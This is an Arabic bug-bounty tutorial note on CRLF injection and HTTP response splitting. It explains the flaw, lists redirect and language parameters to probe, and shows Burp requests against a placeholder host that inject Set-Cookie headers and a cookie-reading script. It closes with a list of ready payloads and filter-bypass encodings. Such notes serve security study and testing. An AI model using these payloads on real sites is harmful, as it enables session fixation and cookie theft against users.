> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[02-edge-and-infrastructure/README|🌐 البنية التحتية والبروكسي]]

---

# ⚡ ثغرة حقن ترويسات الاستجابة (CRLF Injection & HTTP Response Splitting)

> **المرحلة**: 02.6 | **الخطورة**: Medium / High | **متوسط المكافأة**: $500 - $3,000

---

## 1. ما هي الثغرة؟ (Bug Definition & Concept)
تحدث عندما يعتمد الخادم على مدخلات المستخدم لوضعها داخل ترويسات الاستجابة HTTP (مثل ترويسة `Location:` عند إعادة التوجيه أو ترويسة `Set-Cookie:`).
إذا لم يقم السيرفر بتصفية رموز نهاية السطر:
- `` (Carriage Return - `%0d`)
- `
` (Line Feed - `%0a`)
فإن المهاجم يستطيع كسر بنية الترويسات وإضافة ترويسات مخصصة أو إضافة سطرين فارغين (`%0d%0a%0d%0a`) للتحكم في جسم استجابة الـ HTML بالكامل (HTTP Response Splitting)!

---

## 2. الاستطلاع ونقاط الإدخال المعرضة لـ CRLF (Recon & Discovery)
ابحث عن أي معامل URL يتم عكسه داخل ترويسة HTTP:
- معاملات إعادة التوجيه: `/redirect?url=...`
- معاملات تحديد اللغة أو الدولة: `/?lang=en`
- معاملات تتبع المسار: `/?track=123`

---

## 3. كيفية الاكتشاف والاستغلال خطوة بخطوة (Detection & Exploitation Flow)

### الخطوة 1: فحص حقن الترويسة (Header Injection Probe)
في Burp Repeater، أرسل حمولة تحتوي على ترويسة تجريبية:
```http
GET /redirect?url=google.com%0d%0aSet-Cookie:%20hacked=true HTTP/1.1
Host: target.com
```
افحص استجابة السيرفر:
- إذا ظهر في الرد ترويسة جديدة تماماً:
```http
HTTP/1.1 302 Found
Location: google.com
Set-Cookie: hacked=true
```
فالثغرة مؤكدة! تستطيع الآن تثبيت جلسات المستخدمين (Session Fixation) أو إبطال إعدادات الحماية!

---

### الخطوة 2: تحويل CRLF إلى XSS كامل (HTTP Response Splitting)
احقن سطرين فارغين `%0d%0a%0d%0a` متبوعين بكود HTML:
```http
GET /redirect?url=%0d%0a%0d%0a<script>alert(document.cookie)</script> HTTP/1.1
Host: target.com
```
السيرفر يعتبر ما بعد السطرين الفارغين هو جسم الصفحة (Response Body)، وبالتالي يتم تشغيل كود الـ XSS في متصفح الضحية حتى لو كان السيرفر أصلاً يرسل رد 302 فارغ!

---

## 4. ترسانة الحمولات المجهزة (Bypasses & Payloads)

```
%0d%0aSet-Cookie:admin=1
%0d%0aX-XSS-Protection:0
%0d%0aContent-Type:text/html%0d%0a%0d%0a<svg/onload=alert(1)>
%E5%98%8D%E5%98%8A (Unicode CRLF bypass)
%0d%20%0a
%250d%250a (Double URL encoded)
```
